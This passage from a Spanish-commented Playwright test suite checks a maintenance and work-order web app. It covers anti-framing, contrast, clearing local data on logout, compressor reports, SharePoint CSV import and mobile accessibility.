    // sitio de la app) la app se esconde o se abre en su propia ventana.
    const marco = await ctx.newPage();
    await marco.setContent(`<iframe id="m" src="${BASE}" style="width:800px;height:600px"></iframe>`);
    await marco.waitForTimeout(1500);
    const enMarco = await marco.evaluate(() => {
      const f = document.getElementById('m');
      return f ? 'sigue en el marco' : 'salió del marco';
    }).catch(() => 'salió del marco');
    const frame = marco.frames().find(f => f !== marco.mainFrame());
    const escondida = frame ? await frame.evaluate(() => document.documentElement.style.display === 'none').catch(() => null) : null;
    check('Auditoría: dentro de un marco de otro sitio la app no se muestra (o se abre en su propia ventana)',
      escondida === true || enMarco === 'salió del marco' || marco.url().startsWith(BASE.replace('/index.html', '')), { enMarco, escondida, url: marco.url() });
    // En su propia ventana se ve normal.
    const visible = await p.evaluate(() => document.documentElement.style.display !== 'none');
    check('Auditoría: fuera de un marco la app se ve normal', visible);
    // V-01: el texto secundario y los acentos usados como texto llegan a
    // 4,5:1 sobre las superficies, en claro y en oscuro.
    const contraste = await p.evaluate(() => {
      const lum = h => { const v = [1, 3, 5].map(i => parseInt(h.slice(i, i + 2), 16) / 255).map(c => c <= 0.03928 ? c / 12.92 : ((c + 0.055) / 1.055) ** 2.4); return 0.2126 * v[0] + 0.7152 * v[1] + 0.0722 * v[2]; };
      const cr = (a, b) => { const x = lum(a), y = lum(b); return (Math.max(x, y) + 0.05) / (Math.min(x, y) + 0.05); };
      const token = n => getComputedStyle(document.documentElement).getPropertyValue(n).trim().toLowerCase();
      const medir = () => Object.fromEntries(['--text3', '--accent-tx', '--accent2-tx', '--warn-tx'].map(t => [t, Math.min(cr(token(t), token('--surface')), cr(token(t), token('--surface2')))]));
      const claro = medir();
      document.documentElement.setAttribute('data-theme', 'dark');
      const oscuro = medir();
      document.documentElement.removeAttribute('data-theme');
      return { claro, oscuro };
    });
    check('Auditoría: el texto secundario y los acentos como texto se leen (contraste ≥ 4,5:1) en claro y en oscuro',
      [...Object.values(contraste.claro), ...Object.values(contraste.oscuro)].every(v => v >= 4.5), contraste);
    check('Auditoría (fase 1): sin errores de JS', !errs.length, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // Auditoría (S-06 y D-04): al salir se borra la copia local de las
    // órdenes (nombres, observaciones, firmas), menos las que no han subido;
    // y si hay órdenes sin subir, se avisa cuántas antes de salir.
    const { ctx, p, errs } = await nuevaPagina(b);
    const antes = await p.evaluate(async () => {
      localStorage.setItem('ordenesTrabajo_v1_zipaquira', JSON.stringify([{ NumeroOrden: 'OT-A', _pendienteSync: true }, { NumeroOrden: 'OT-B', Observaciones: 'privada' }]));
      localStorage.setItem('ordenesTrabajo_v1_peru', JSON.stringify([{ NumeroOrden: 'OT-C' }]));
      googleAccessToken = ''; sessionStorage.setItem('gToken', 'SESS.x');
      const avisos = [];
      window.confirmarAccion = async o => { avisos.push(o.titulo + ' | ' + o.aceptar + ' | ' + o.cancelar); return false; };
      await salirDelSistema();
      return { avisos, sigue: sessionStorage.getItem('gToken'), zipa: JSON.parse(localStorage.getItem('ordenesTrabajo_v1_zipaquira')).length };
    });
    check('Auditoría: al salir con órdenes sin subir avisa cuántas y deja quedarse',
      antes.avisos.join() === 'Hay 1 orden sin subir | Salir de todas formas | Quedarme' && antes.sigue === 'SESS.x' && antes.zipa === 2, antes);
    await Promise.all([p.waitForEvent('load'), p.evaluate(() => { window.confirmarAccion = async () => true; setTimeout(() => salirDelSistema(), 20); })]);
    const despues = await p.evaluate(() => ({
      zipa: JSON.parse(localStorage.getItem('ordenesTrabajo_v1_zipaquira') || 'null'),
      peru: localStorage.getItem('ordenesTrabajo_v1_peru'), token: sessionStorage.getItem('gToken'),
    }));
    check('Auditoría: al salir se borra la copia local de las órdenes y solo quedan las que no han subido',
      JSON.stringify(despues.zipa) === JSON.stringify([{ NumeroOrden: 'OT-A', _pendienteSync: true }]) && despues.peru === null && despues.token === null, despues);
    check('Auditoría (salir): sin errores de JS', !errs.length, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // "¡Toca ya!" que no se quitaba: CA2 con 13.482 h mostraba el informe
    // anual en 8.000 h porque su estado quedó atrás aunque la orden de esa
    // marca ya existía; CA3, porque su hora base (10.000) ya cubría la marca.
    // La pantalla tiene que decir 16.000 h y la revisión automática tiene que
    // adelantar el estado a 8.000 sin crear órdenes. CB1 sigue normal.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id = await p.evaluate(() => OPERACIONES.zipaquira.spreadsheetId);
    fake.crear(id, 'HorasEquipos', [
      ['Equipo', 'HorasActuales', 'UltimaActualizacion', 'HoraBaseInformes'],
      ['CA2', '13482', 'hoy', ''],
      ['CA3', '13845', 'hoy', '10000'],
      ['CB1', '26877', 'hoy', ''],
    ]);
    fake.crear(id, 'InformeAnualEstado', [['Equipo', 'UltimaGeneracionHoras'], ['CA2', '5000'], ['CA3', ''], ['CB1', '24000']]);
    const proxima = () => p.evaluate(async () => {
      abrirPlanMantenimiento('zipaquira'); pmMostrarSubTab('informeanual'); await pmRenderInformeAnual();
      const filas = [...document.querySelectorAll('#pmInformeAnualContenido tbody tr')].map(tr => [...tr.cells].map(c => c.textContent.trim()));
      const de = eq => { const f = filas.find(x => x[0] === eq); return f ? f[2] + ' · ' + f[3] : 'no está'; };
      return { CA2: de('CA2'), CA3: de('CA3'), CB1: de('CB1') };
    });
    await p.evaluate(() => {
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      allOrdenes = [{ id: 'ORD-77', NumeroOrden: 'ORD-77', Equipo: 'CA2', Estado: 'Pendiente', OrigenInforme: 'anual|CA2|8000' }];
    });
    const antes = await proxima();
    const res = await p.evaluate(async () => {
      Object.keys(_cacheLecturasHojas).forEach(k => delete _cacheLecturasHojas[k]);
      const r = await verificarInformeAnualYGenerar(new Set());
      return { creadas: r.creadas, error: r.error, ordenes: allOrdenes.length };
    });
    const estado = Object.fromEntries(fake.hoja(id, 'InformeAnualEstado').slice(1).map(f => [f[0], f[1]]));
    await p.evaluate(() => Object.keys(_cacheLecturasHojas).forEach(k => delete _cacheLecturasHojas[k]));
    const despues = await proxima();
    check('Plan: el informe anual ya no muestra "¡Toca ya!" en una marca que tiene su orden (CA2) o que cubre la hora base (CA3)',
      antes.CA2 === '16.000 h · faltan 2.518 h' && antes.CA3 === '16.000 h · faltan 2.155 h' && antes.CB1 === '32.000 h · faltan 5.123 h', antes);
    check('Plan: la revisión automática adelanta esos estados a 8.000 sin crear órdenes, y la pantalla sigue igual',
      !res.error && res.creadas === 0 && res.ordenes === 1 && estado.CA2 === '8000' && estado.CA3 === '8000' && estado.CB1 === '24000'
      && JSON.stringify(despues) === JSON.stringify(antes), { res, estado, despues });
    check('Plan: sin errores de JS', !errs.length, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // Reporte de compresores de Perú: sus 7 compresores, cada uno con las variables de su panel
    // (Hanwha o Centac); los Hanwha, con las de su
    // lista de lecturas (estado y nivel de aceite de lista, observaciones de
    // texto), en su propia hoja sin las columnas de Zipaquirá; el horómetro
    // ("Compresor en marcha") alimenta las horas del Plan y Variables grafica
    // solo los números.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id = await p.evaluate(() => OPERACIONES.peru.spreadsheetId);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      window.alert = () => {}; window.confirmarAccion = async () => true;
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'peru'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.peru.spreadsheetId;
      await showPanel('cronograma'); await espera(600);
      cronMostrarSubTab('compresores'); await espera(800);
      const out = {};
      const sel = document.getElementById('rc_compresor');
      out.grupos = [...sel.querySelectorAll('optgroup')].map(g => g.label + ':' + [...g.children].map(o => o.value).join(','));
      out.pideHora = document.getElementById('rc_hora').closest('.field').style.display !== 'none';
      sel.value = 'CB3'; _actualizarCamposMedicionesCompresor();
      const cont = document.getElementById('rc_camposMediciones');
      out.campos = cont.querySelectorAll('input, select, textarea').length;
      out.opcionesNivel = [...document.querySelectorAll('#rc_peNivelAceite option')].map(o => o.value).filter(Boolean).join(',');
      // Los Centac (CA3, CB1, CB2) llevan las variables de su panel.
      sel.value = 'CA3'; _actualizarCamposMedicionesCompresor();
      out.camposCentac = cont.querySelectorAll('input, select, textarea').length;
      out.centacTieneEtapa = !!document.getElementById('rc_pcEtapa3Vib') && !document.getElementById('rc_peEstado');
      sel.value = 'CB3'; _actualizarCamposMedicionesCompresor();
      document.getElementById('rc_tecnico').value = 'Otras';
      document.getElementById('rc_tecnicoOtro').value = 'Técnico Perú';
      // Sin el estado no se guarda.
      await guardarReporteCompresor();
      out.sinEstado = document.getElementById('rc_msg').textContent;
      document.getElementById('rc_peEstado').value = 'Operando';
      document.getElementById('rc_pePresionSistema').value = '64';
      document.getElementById('rc_peHorasMarcha').value = '10490.5';
      await guardarReporteCompresor();
      out.horasDecimal = document.getElementById('rc_msg').textContent;
      document.getElementById('rc_peHorasMarcha').value = '10490';
      document.getElementById('rc_peNivelAceite').value = 'Medio alto';
      document.getElementById('rc_peObservaciones').value = 'Sin novedad';
      await guardarReporteCompresor();
      out.guardado = document.getElementById('rc_msg').textContent;
      const rep = allReportesCompresores.find(x => x.Compresor === 'CB3');
      verReporteCompresor(rep && rep.Codigo);
      out.codigo = rep && rep.Codigo;
      const vista = [...document.querySelectorAll('body > div')].filter(d => /Reporte de Compresor —/.test(d.textContent)).pop();
      out.vista = vista ? vista.textContent : '';
      if (vista) vista.remove();
      const ap = _apartadosVariablesDe('peru').find(a => a.key === 'compresores');
      out.variables = ap ? ap.fuentes[0].campos('CA1').length : 0;
      return out;
    });
    const hoja = fake.hoja(id, 'ReporteCompresores');
    const fila = Object.fromEntries((hoja[0] || []).map((c, i) => [c, (hoja[1] || [])[i]]));
    const horas = (fake.hoja(id, 'HorasEquipos').find(f => f[0] === 'CB3') || [])[1];
    check('Perú: el reporte de compresores lista sus 7 por grupo, sin franja horaria; un Hanwha con sus 35 variables y un Centac con sus 23',
      r.grupos.join(' | ') === 'Alta Presión:CA1,CA2,CA3 | Baja Presión:CB1,CB2,CB3,CB4' && !r.pideHora && r.campos === 35
      && r.camposCentac === 23 && r.centacTieneEtapa
      && r.opcionesNivel === 'Alto,Medio alto,Medio,Medio bajo,Bajo', r);
    check('Perú: pide el estado del compresor y que el horómetro sea un número entero',
      r.sinEstado === 'Completa el campo "Estado del compresor".' && r.horasDecimal === 'El campo "Compresor en marcha [h]" debe ser un número entero.', r);
    check('Perú: guarda en su propia hoja (sin columnas de Zipaquirá) y las horas de CB3 pasan al Plan',
      /^Reporte guardado correctamente\. Horas de CB3 actualizadas\./.test(r.guardado)
      && !(hoja[0] || []).includes('DPT') && !(hoja[0] || []).includes('BHorasUso')
      && fila.Compresor === 'CB3' && fila.EstadoCompresor === 'Operando' && fila.PresionSistema === '64' && fila.HorasEnMarcha === '10490'
      && fila.NivelAceite === 'Medio alto' && fila.Observaciones === 'Sin novedad' && horas === '10490',
      { msg: r.guardado, cols: (hoja[0] || []).length, fila, horas });
    check('Perú: el reporte se ve con sus variables y Variables grafica solo las 31 numéricas',
      /Nivel de aceite\s*Medio alto/.test(r.vista) && /Presión del sistema \[PSI\]\s*64/.test(r.vista) && r.variables === 31,
      { vista: r.vista.slice(0, 200), variables: r.variables });
    check('Perú (reporte de compresores): sin errores de JS', !errs.length, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // Importar las lecturas de la lista de SharePoint de Perú: se agregan como
    // reportes, en orden de fecha y con su hora real (IDEJECUCION), los valores
    // limpios y los encabezados con tildes y comillas reconocidos. Lo que no es
    // de los Hanwha se salta, y volver a importar el mismo archivo no repite
    // nada. El horómetro más reciente de cada compresor pasa al Plan.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id = await p.evaluate(() => OPERACIONES.peru.spreadsheetId);
    const csv = [
      'IDEJECUCION,TecnicoFinalizacion,Sistema,Equipo,Estado,Fecha,Presiòn del sistema ,"Cojinete motor  ""de"" Temperatura",Vibracion Etapa 1, Comprensor en marcha,NivelAceite,Observaciones,LOAD %,Tipo de elemento',
      '20261117061302,Técnico Uno,Baja,CB4,OPERANDO,2026-11-17,64,57,0.28999999999999998,10686,MEDIO ALTO,Ninguno,0,Elemento',
      '20261117060344,Técnico Uno,Alta,CA2,NO OPERANDO,2026-11-17,74,54,0.23,10544,ALTO,,0,Elemento',
      '20261116180000,Técnico Dos,Alta,CA3,OPERANDO,2026-11-16,70,50,0.3,9000,ALTO,,0,Elemento',
      '20261116170000,Técnico Dos,Baja,CB4,OPERANDO,2026-11-16,63,56,0.27,10670,MEDIO,"trabajando, sin novedad",0,Elemento',
    ].join('\n');
    const r = await p.evaluate(async csv => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      window.alert = m => { window._alertas = (window._alertas || []).concat(String(m)); };
      window._preguntas = []; window.confirmarAccion = async o => { window._preguntas.push(o.titulo + ' | ' + o.texto); return true; };
      window._avisos = []; window.aviso = m => { window._avisos.push(String(m)); };
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'peru'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.peru.spreadsheetId;
      await showPanel('cronograma'); await espera(600);
      cronMostrarSubTab('compresores'); await espera(800);
      const out = { boton: document.getElementById('rc_importarWrap').style.display !== 'none' };
      const archivo = new File([csv], 'query.csv', { type: 'text/csv' });
      await rcImportarSharePoint(archivo);
      out.primera = { preguntas: window._preguntas.slice(), avisos: window._avisos.slice(), alertas: window._alertas || [] };
      window._preguntas = []; window._avisos = [];
      await rcImportarSharePoint(archivo);
      out.segunda = { preguntas: window._preguntas.slice(), avisos: window._avisos.slice() };
      // La lista de los Centac: otros encabezados; sus lecturas van a sus columnas.
      window._preguntas = []; window._avisos = [];
      const centac = [
        '"Fecha","IDEJECUCION","Equipo","TecnicoFinalizacion","Sistema","PRESION SP","PRESION SISTEMA","ASPIRACION % ABIERTO","BYPASS % ABIERTO","CORRIENTE","POTENCIA","EN MARCHA HRS","CARGMIN","CARG","ARRANQUE","ETAPA 1 PRESION","ETAPA 1 TEMP","ETAPA 1 VIB","ETAPA 2 PRESION","ETAPA 2 TEMP","ETAPA 2 VIB","ETAPA 3 PRESION","ETAPA 3 VIB","ETAPA 3 TEMP","PRESION DEL ACEITE","TEMP DE ACEITE","Valor de transformacion de","NivelAceite"',
        '"30/10/2026 05:16","20261030051336","CA3","Técnico Tres","ALTA","79","81.5","100","100","472","94825","88959","14617","88309","242","-1","32","0.39","9","29","0.27","9","0.24","34","27.5","57","2.38","ALTO"',
        '"30/10/2026 06:00","20261030060000","CB4","Técnico Tres","BAJA","79","81.5","100","100","472","94825","88959","14617","88309","242","-1","32","0.39","9","29","0.27","9","0.24","34","27.5","57","2.38","ALTO"',
      ].join('\n');
      await rcImportarSharePoint(new File([centac], 'LECT_COMP_CENTAC.csv', { type: 'text/csv' }));
      out.centac = { preguntas: window._preguntas.slice(), avisos: window._avisos.slice() };
      out.horaEsperada = new Date(2026, 10, 17, 6, 13, 2).toISOString();
      out.lista = allReportesCompresores.map(x => x.Codigo.replace(/^(RC-\d+)-.*/, '$1') + ' ' + x.Compresor).sort().join(', ');
      return out;
    }, csv);
    const hoja = fake.hoja(id, 'ReporteCompresores');
    const filas = hoja.slice(1).map(f => Object.fromEntries(hoja[0].map((c, i) => [c, f[i]])));
    const de = cod => filas.find(f => String(f.Codigo).startsWith(cod + '-')) || {};
    const horas = eq => (fake.hoja(id, 'HorasEquipos').find(f => f[0] === eq) || [])[1];
    check('Perú: importar de SharePoint agrega las lecturas de los Hanwha en orden, con su hora real, y salta las de otros equipos',
      r.boton && filas.filter(f => f.Compresor !== 'CA3').length === 3 && r.primera.preguntas.length === 1 && /^¿Importar 3 lecturas\?/.test(r.primera.preguntas[0]) && /CA3/.test(r.primera.preguntas[0])
      && de('RC-0001').Compresor === 'CB4' && de('RC-0002').Compresor === 'CA2' && de('RC-0003').Compresor === 'CB4'
      && de('RC-0003').FechaRegistro === r.horaEsperada && de('RC-0003').Fecha === '2026-11-17' && de('RC-0003').IdOrigen === '20261117061302'
      && de('RC-0003').Tecnico === 'Técnico Uno' && /^SharePoint/.test(de('RC-0003').RegistradoPor),
      { primera: r.primera, filas: filas.map(f => [f.Codigo, f.Compresor, f.Fecha, f.FechaRegistro, f.IdOrigen].join(' ')) });
    check('Perú: los valores importados quedan limpios (estado y nivel de aceite de la lista, decimales sin cola, encabezados con tilde y comillas)',
      de('RC-0003').EstadoCompresor === 'Operando' && de('RC-0002').EstadoCompresor === 'No operando'
      && de('RC-0003').NivelAceite === 'Medio alto' && de('RC-0003').VibracionEtapa1 === '0.29' && de('RC-0003').PresionSistema === '64'
      && de('RC-0003').TempCojineteDE === '57' && de('RC-0003').HorasEnMarcha === '10686' && de('RC-0003').LoadPorcentaje === '0'
      && de('RC-0001').Observaciones === 'trabajando, sin novedad' && de('RC-0002').Observaciones === '',
      { 'RC-0003': de('RC-0003'), 'RC-0001': de('RC-0001').Observaciones });
    check('Perú: el horómetro más reciente de cada compresor pasa al Plan, y volver a importar el mismo archivo no repite nada',
      horas('CB4') === '10686' && horas('CA2') === '10544'
      && /Se importaron 3 lecturas/.test(r.primera.avisos.join(' ')) && /Horas de (CB4, CA2|CA2, CB4) actualizadas/.test(r.primera.avisos.join(' '))
      && !r.segunda.preguntas.length && /No hay lecturas nuevas/.test(r.segunda.avisos.join(' ')) && /3 ya estaban/.test(r.segunda.avisos.join(' '))
      && r.lista === 'RC-0001 CB4, RC-0002 CA2, RC-0003 CB4, RC-0004 CA3',
      { horas: [horas('CB4'), horas('CA2')], primera: r.primera.avisos, segunda: r.segunda, lista: r.lista });
    const centac = filas.find(f => f.Compresor === 'CA3') || {};
    check('Perú: la lista de los Centac se importa a sus columnas (CA3), salta los Hanwha y su horómetro con decimales pasa al Plan',
      filas.length === 4 && /^¿Importar 1 lecturas\?/.test(r.centac.preguntas[0] || '') && /compresores Centac/.test(r.centac.preguntas[0] || '')
      && /Se saltan las lecturas de CB4: este archivo es de los Centac \(CA3, CB1, CB2\)/.test(r.centac.preguntas[0] || '')
      && centac.CHorasEnMarcha === '88959' && centac.CEtapa1Vib === '0.39' && centac.CTempAceite === '57' && centac.NivelAceite === 'Alto'
      && centac.CValorTransformacion === '2.38' && centac.HorasEnMarcha === '' && centac.IdOrigen === '20261030051336' && horas('CA3') === '88959',
      { centac: r.centac, fila: centac, horas: horas('CA3') });
    check('Perú (importar de SharePoint): sin errores de JS', !errs.length, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // Auditoría (A-01, A-02, A-03 y V-02), en un celular: cada campo tiene
    // nombre (su título unido o un aria-label), cada botón dice qué hace,
    // todo lo que se toca mide al menos 44 px y no queda letra de menos de
    // 12 px. En computador el tamaño de los controles no cambia.
    const fake = sheetsEnMemoria();
    const movil = await b.newContext({ viewport: { width: 390, height: 844 }, isMobile: true, hasTouch: true, deviceScaleFactor: 1, timezoneId: 'America/Bogota' });
    await movil.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    await movil.route('**/sheets/v4/**', fake.route);
    const p = await movil.newPage();
    const errs = []; p.on('pageerror', e => errs.push(String(e)));
    await p.goto(BASE, { waitUntil: 'load' });
    await p.waitForTimeout(500);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const out = { vistas: 0, sinNombre: [], botonSinNombre: [], chicos: [], letraChica: [] };
      const visible = el => { const c = el.getBoundingClientRect(); return c.width > 0 && c.height > 0 && getComputedStyle(el).visibility !== 'hidden'; };
      const nombre = el => (el.getAttribute('aria-label') || '').trim()
        || (el.getAttribute('aria-labelledby') || '').split(/\s+/).map(i => document.getElementById(i)?.textContent || '').join('').trim()
        || [...(el.labels || [])].map(l => l.textContent).join('').trim() || (el.placeholder || '').trim() || (el.title || '').trim();
      const revisar = (raiz, vista) => {
        out.vistas++;
        for (const el of raiz.querySelectorAll('input:not([type=hidden]):not([type=file]), select, textarea')) {
          if (visible(el) && !nombre(el)) out.sinNombre.push(vista + ': ' + (el.id || el.dataset.campo || el.outerHTML.slice(0, 60)));
        }
        for (const el of raiz.querySelectorAll('button')) {
          if (visible(el) && !(el.textContent.trim() || el.getAttribute('aria-label') || el.title)) out.botonSinNombre.push(vista + ': ' + el.outerHTML.slice(0, 80));
        }
        for (const el of raiz.querySelectorAll('button, input:not([type=hidden]):not([type=file]):not([type=range]), select, textarea, summary')) {
          if (!visible(el)) continue;
          // Una casilla dentro de su etiqueta se toca por la etiqueta.
          const caja = ((el.type === 'checkbox' || el.type === 'radio') && el.closest('label')) || el;
          const c = caja.getBoundingClientRect();
          if (c.height < 43.5 || c.width < 43.5) out.chicos.push(`${vista}: ${el.id || el.textContent.trim().slice(0, 20) || el.tagName} ${Math.round(c.width)}x${Math.round(c.height)}`);
        }
        for (const el of raiz.querySelectorAll('*')) {
          if (el.closest('svg') || !visible(el) || ![...el.childNodes].some(n => n.nodeType === 3 && n.textContent.trim().length > 1)) continue;
          const fs = parseFloat(getComputedStyle(el).fontSize);
          if (fs < 12) out.letraChica.push(`${vista}: ${fs}px "${el.textContent.trim().slice(0, 30)}"`);
        }
      };
      revisar(document.getElementById('loginOverlay'), 'entrada');
      document.getElementById('loginOverlay')?.remove();
      window.confirmarAccion = async () => true; window.alert = () => {};
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionAutenticada = true; _aplicarRolUI();
      currentUser = { name: 'Ana Prueba', email: 'a@x' };
      operacionActual = 'zipaquira'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      const panel = () => document.querySelector('.panel.active');
      for (const pn of ['nueva', 'pendientes', 'lista', 'historico', 'dashboard', 'novedades']) { showPanel(pn); await espera(250); revisar(panel(), pn); }
      showPanel('cronograma'); await espera(300);
      for (const s of ['temporal', 'compresores', 'secadores', 'formacion', 'condiciones', 'dashboard', 'herramienta', 'observaciones']) { cronMostrarSubTab(s); await espera(300); revisar(panel(), 'reportes/' + s); }
      // Las acciones de la tabla de Entrega de turno (antes solo un ícono).
      allEntregasTurno = [{ Codigo: 'ENT-0007', Fecha: '2026-11-18', TurnoId: 'turno1', TurnoNombre: 'Turno 1', EntregadoPor: 'A', RecibidoPor: 'B' }];
      cronMostrarSubTab('temporal'); await espera(200); renderTablaEntregasTurno();
      out.accionesEntrega = [...document.querySelectorAll('#et_tablaWrap tbody button')].map(x => x.getAttribute('aria-label')).join(' | ');
      revisar(document.getElementById('et_tablaWrap'), 'entregas');
      // La casilla de una actividad se toca en 44 px y se llama como la actividad.
      const casilla = document.querySelector('input[id^="cronCheck_"]');
      out.casilla = casilla ? { nombre: nombre(casilla), caja: Math.round((casilla.closest('label') || casilla).getBoundingClientRect().height) } : null;
      showPanel('inventario'); await espera(300);
      for (const s of ['movimiento', 'producto', 'reportes']) { invMostrarSubTab(s); await espera(300); revisar(panel(), 'inventario/' + s); }
      showPanel('variables'); await espera(300); variablesMostrarSubTab('compresores'); await espera(300); revisar(panel(), 'variables');
      // El título de un campo, al tocarlo, lleva al campo.
      showPanel('nueva'); await espera(200);
      document.querySelector('label[for="f_fechaInicio"]')?.click();
      out.tituloEnfoca = document.activeElement?.id;
      return out;
    });
    check('Auditoría (celular): todos los campos tienen nombre (título unido o aria-label)', r.vistas >= 20 && !r.sinNombre.length, r.sinNombre.slice(0, 8));
    check('Auditoría (celular): todos los botones dicen qué hacen; los de la tabla de entregas, con su código',
      !r.botonSinNombre.length && r.accionesEntrega === 'Ver ENT-0007 | PDF de ENT-0007 | Eliminar ENT-0007', { sin: r.botonSinNombre.slice(0, 5), acciones: r.accionesEntrega });
    check('Auditoría (celular): todo lo que se toca mide al menos 44 px', !r.chicos.length, r.chicos.slice(0, 10));
    check('Auditoría (celular): no hay letra de menos de 12 px', !r.letraChica.length, r.letraChica.slice(0, 10));
    check('Auditoría (celular): la casilla de una actividad se toca en 44 px y se llama como la actividad',
      r.casilla && r.casilla.caja >= 44 && r.casilla.nombre.length > 10, r.casilla);
    check('Auditoría: tocar el título de un campo lleva al campo', r.tituloEnfoca === 'f_fechaInicio', r.tituloEnfoca);
    check('Auditoría (celular): sin errores de JS', !errs.length, errs.slice(0, 2));
    await movil.close();
    // En computador (con mouse) los controles no crecen; el título del campo
    // va en 14 px, como manda la escala de letra (auditoría E3).
    const { ctx, p: pc } = await nuevaPagina(b);
    const enPc = await pc.evaluate(() => {
      document.getElementById('loginOverlay')?.remove();
      showPanel('nueva');
      const etiqueta = document.getElementById('f_tipo').closest('.field').querySelector('label');
      return { campo: Math.round(document.getElementById('f_tipo').getBoundingClientRect().height), letra: getComputedStyle(etiqueta).fontSize };
    });
    check('Auditoría (computador): los campos no crecen a 44 px y su título va en 14 px, el de la escala de letra', enPc.campo < 44 && enPc.letra === '14px', enPc);
    await ctx.close();
  }
  {
    // Auditoría (R-03 y R-04): el mapa del mundo ya no va dentro de
    // index.html; se baja de vendor/ cuando el mapa entra en pantalla. Y los
    // relojes de la pantalla no trabajan con la app en segundo plano.
    const html = fs.readFileSync(path.join(__dirname, '..', 'index.html'), 'utf8');
    const sw = fs.readFileSync(path.join(__dirname, '..', 'sw.js'), 'utf8');
    check('Auditoría: el mapa del mundo ya no va dentro de index.html y queda en el caché para verse sin señal',
      !/jsVectorMap\.addMap\("world"/.test(html) && /'\.\/vendor\/jsvectormap\.min\.js'/.test(sw) && /'\.\/vendor\/jsvectormap-mundo\.js'/.test(sw));
    const pedidos = [];
    const { ctx, p, errs } = await nuevaPagina(b, { '**/vendor/jsvectormap*': r => { pedidos.push(r.request().url().split('/').pop()); r.continue(); } });
    // Lo que importa es que la página no tenga la librería antes de ver el
    // mapa (el service worker también baja los dos archivos, para tenerlos
    // sin señal, por eso se cuentan sin repetir).
    await p.setViewportSize({ width: 390, height: 700 });
    pedidos.length = 0;
    await p.reload({ waitUntil: 'load' }); await p.waitForTimeout(800);
    const antes = await p.evaluate(() => ({ libreria: typeof jsVectorMap, mapa: !!document.querySelector('#mapaOperacion svg'), arriba: Math.round(document.getElementById('mapaOperacion').getBoundingClientRect().top) }));
    const r = await p.evaluate(async () => {
      document.getElementById('loginOverlay')?.remove();
      showPanel('inicio');
      document.getElementById('mapaOperacion').scrollIntoView();
      for (let i = 0; i < 40 && !document.querySelector('#mapaOperacion svg path'); i++) await new Promise(x => setTimeout(x, 100));
      return { libreria: typeof jsVectorMap, regiones: document.querySelectorAll('#mapaOperacion svg path').length, marcas: document.querySelectorAll('#mapaOperacion svg circle').length };
    });
    check('Auditoría: el mapa de Inicio se baja solo al verse y se dibuja con sus 5 sedes',
      antes.libreria === 'undefined' && !antes.mapa && r.libreria === 'function' && r.regiones > 100 && r.marcas >= 5
      && [...new Set(pedidos)].sort().join(',') === 'jsvectormap-mundo.js,jsvectormap.min.js', { antes, r, pedidos });
    // Relojes: con la app oculta el cronómetro de un reporte no se pinta; al volver, sí.
    const reloj = await p.evaluate(() => {
      const el = document.createElement('div');
      el.className = 'cron-timer'; el.id = 'cronTimer_prueba_cp_0800'; el.setAttribute('data-hora', '08:00'); el.textContent = 'sin pintar';
      document.body.appendChild(el);
      Object.defineProperty(document, 'hidden', { configurable: true, get: () => true });
      _iniciarCronometrosCheckpoints();
      const oculto = el.textContent;
      Object.defineProperty(document, 'hidden', { configurable: true, get: () => false });
      document.dispatchEvent(new Event('visibilitychange'));
      const visible = el.textContent;
      el.remove(); _actualizarCronometrosCheckpoints();
      return { oculto, visible };
    });
    check('Auditoría: con la app en segundo plano el cronómetro no se pinta, y al volver se pone al día',
      reloj.oculto === 'sin pintar' && /Abre a las|Quedan|Tiempo agotado/.test(reloj.visible), reloj);
    // V-04: cada gráfica dice qué muestra y sus datos principales.
    const graficas = await p.evaluate(async () => {
      await _cargarGraficas();
      const tarjeta = document.createElement('div');
      tarjeta.className = 'card';
      tarjeta.innerHTML = '<div class="card-head">Órdenes por estado</div><div class="card-body"><canvas id="gPrueba1"></canvas><canvas id="gPrueba2"></canvas></div>';
      document.body.appendChild(tarjeta);
      const g1 = new Chart(document.getElementById('gPrueba1'), { type: 'bar', data: { labels: ['Lun', 'Mar', 'Mié'], datasets: [{ label: 'Presión (psi)', data: [98, 101.5, 104] }] }, options: { animation: false } });
      const g2 = new Chart(document.getElementById('gPrueba2'), { type: 'doughnut', data: { labels: ['Pendiente', 'Cerrada'], datasets: [{ data: [3, 6] }] }, options: { animation: false } });
      const r = { barras: document.getElementById('gPrueba1').getAttribute('aria-label'), rol: document.getElementById('gPrueba1').getAttribute('role'), dona: document.getElementById('gPrueba2').getAttribute('aria-label') };
      g1.destroy(); g2.destroy(); tarjeta.remove();
      return r;
    });
    check('Auditoría: cada gráfica tiene nombre para el lector de pantalla (qué muestra y sus datos principales)',
      graficas.rol === 'img' && graficas.barras === 'Gráfica: Órdenes por estado. Presión (psi): 3 dato(s), el último 104 (Mié)'
      && graficas.dona === 'Gráfica: Órdenes por estado. Pendiente: 3, Cerrada: 6', graficas);
